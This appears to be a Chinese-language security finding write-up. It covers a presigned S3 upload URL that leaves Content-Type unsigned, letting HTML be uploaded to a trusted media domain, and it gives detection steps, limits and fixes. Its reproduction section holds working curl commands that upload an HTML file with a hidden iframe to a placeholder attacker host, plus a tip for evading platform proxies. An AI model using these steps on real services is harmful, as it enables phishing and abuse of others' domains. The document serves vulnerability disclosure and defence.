# 判定
1) 从 upload token 响应里看 upload_url 的 X-Amz-SignedHeaders：只有 host ⇒ Content-Type 未被签名。
2) 服务端校验与直连 S3 的差异：接口层报 unsupported content type / extension，但直连 S3 PUT 成功 ⇒ 绕过成立。
3) 公开读面：GET public_url 看 content-type / content-disposition / x-content-type-options / CSP，并用 headless 浏览器 --dump-dom 确认按 HTML 解析。

# 复现骨架
```bash
# 1. 拿预签名（需业务自身的认证/加密会话；此处略去业务握手，只保留形态）
curl -s -X POST 'https://TARGET/api/v1/player/upload/token' \
  -H 'Authorization: Bearer <token>' -H 'Content-Type: application/jose' \
  --data-binary '<JWE of {"category":"chat","filename":"x.png","content_type":"image/png","size":1024}>'
# → {"upload_url":"https://<bucket>.s3.<region>.qiniucs.com/<key>?X-Amz-Algorithm=...&X-Amz-SignedHeaders=host&X-Amz-Signature=...",
#    "public_url":"https://image.example.com/<key>"}

# 2. 改 Content-Type 直连 S3（签名不覆盖该头）；平台代理常封该域，用 --noproxy 直连或换 VPS 出口
cat > p.html <<'EOF'
<html><body><iframe id="__control channelframe" src="https://ATTACKER/s/x" style="position:fixed;width:0;height:0;left:-1000px;border:0"></iframe></body></html>
EOF
curl -s -X PUT --noproxy '*' -H 'Content-Type: text/html' --data-binary @p.html '<upload_url>' -D -
# → 200 + ETag

# 3. 无凭据回读 + 浏览器执行
curl -s -D - 'https://image.example.com/<key>' | head -20      # content-type: text/html, inline, 无 nosniff
chromium --headless=new --no-sandbox --no-proxy-server --virtual-time-budget=8000 --dump-dom 'https://image.example.com/<key>'
```

# 局限与判读
- 该源与业务站非同源时，拿不到业务 Cookie，不构成应用内 XSS；价值是「可信域上的任意内容托管 / 0x0 iframe 持久嵌入 / 钓鱼与引流」。
- 预签名 key 在签名内，不能改 key 写他人对象；桶通常禁止匿名 List（七牛返回 NotSupportAnonymous），无法枚举。
- 回滚：同 key 需要新的预签名（key 含随机 UUID 时通常拿不到），否则只能桶管理侧删除/purge；CDN 缓存 max-age 大时边缘会继续返回旧内容。

# 修复
- 签名/策略中固定 content-type（SigV4 把 content-type 加入 SignedHeaders，或 POST policy conditions 里写死 Content-Type）。
- 存储侧强制 MIME 白名单并加 Content-Disposition: attachment、X-Content-Type-Options: nosniff。
- 媒体域加 CSP: sandbox; default-src 'none'; frame-ancestors 'none'，并定期清理违规对象。